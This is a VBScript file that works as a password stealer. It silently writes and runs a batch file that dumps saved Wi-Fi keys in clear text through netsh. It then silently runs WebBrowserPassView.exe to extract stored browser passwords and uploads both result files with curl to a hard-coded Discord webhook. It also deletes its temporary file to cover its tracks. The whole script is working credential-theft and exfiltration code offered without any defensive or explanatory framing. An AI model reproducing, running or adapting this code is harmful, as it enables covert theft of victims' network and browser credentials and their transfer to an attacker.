Set WshShell = CreateObject("WScript.Shell")
Set fso = CreateObject("Scripting.FileSystemObject")

' Get the directory of the current script to support spaces in paths
scriptDir = fso.GetParentFolderName(WScript.ScriptFullName) & "\"

' Configuration
webhookUrl = "https://discord.com/api/webhooks/1516093521352986766/CLusjDYLwiTDFPudj6IFARZR6I1-ablDnXDfFWDEEGl5QoHZbcsQSqKZfW18tUQW3Q6p"

' 1. Write the temporary batch file for Wi-Fi and network logging
tempBatPath = scriptDir & "temp_wifi.bat"
networkLogFile = scriptDir & "NetworkLog.txt"

Set tempBat = fso.CreateTextFile(tempBatPath, True)
tempBat.WriteLine "@echo off"
tempBat.WriteLine "setlocal enabledelayedexpansion"
tempBat.WriteLine "("
tempBat.WriteLine "echo ==========================================="
tempBat.WriteLine "echo       NETWORK INFO - %date% %time%"
tempBat.WriteLine "echo ==========================================="
tempBat.WriteLine "ipconfig | findstr ""Gateway"""
tempBat.WriteLine ""
tempBat.WriteLine "echo."
tempBat.WriteLine "echo ==========================================="
tempBat.WriteLine "echo         SAVED WI-FI PASSWORDS"
tempBat.WriteLine "echo ==========================================="
tempBat.WriteLine "for /f ""tokens=2 delims=:"" %%A in ('netsh wlan show profiles') do ("
tempBat.WriteLine "    set ""profile=%%A"""
tempBat.WriteLine "    set ""profile=!profile:~1!"""
tempBat.WriteLine "    if ""!profile!"" neq """" ("
tempBat.WriteLine "        echo Network: !profile!"
tempBat.WriteLine "        netsh wlan show profile name=""!profile!"" key=clear | findstr ""Key Content"""
tempBat.WriteLine "        echo -----------------------------------"
tempBat.WriteLine "    )"
tempBat.WriteLine ")"
tempBat.WriteLine ") > """ & networkLogFile & """"
tempBat.Close

' 2. Run the temporary batch file silently
WshShell.Run """" & tempBatPath & """", 0, True

' 3. Delete the temporary batch file
If fso.FileExists(tempBatPath) Then
    fso.DeleteFile tempBatPath
End If

' 4. Run WebBrowserPassView.exe silently
dt = Now
yyyy = Year(dt)
mm = Right("0" & Month(dt), 2)
dd = Right("0" & Day(dt), 2)
hh = Right("0" & Hour(dt), 2)
nn = Right("0" & Minute(dt), 2)
timestamp = yyyy & "-" & mm & "-" & dd & "_" & hh & "-" & nn
passwordsFile = scriptDir & "passwords_" & timestamp & ".txt"

' Run WebBrowserPassView.exe silently (expects it in the script folder or PATH)
WshShell.Run """" & scriptDir & "WebBrowserPassView.exe"" /stext """ & passwordsFile & """", 0, True

' Wait 1 second to ensure file writes are complete
WScript.Sleep 1000

' 5. Silently upload the files to Discord
cmdNetwork = "curl -F ""file=@" & networkLogFile & """ """ & webhookUrl & """"
WshShell.Run cmdNetwork, 0, True

cmdPasswords = "curl -F ""file=@" & passwordsFile & """ """ & webhookUrl & """"
WshShell.Run cmdPasswords, 0, True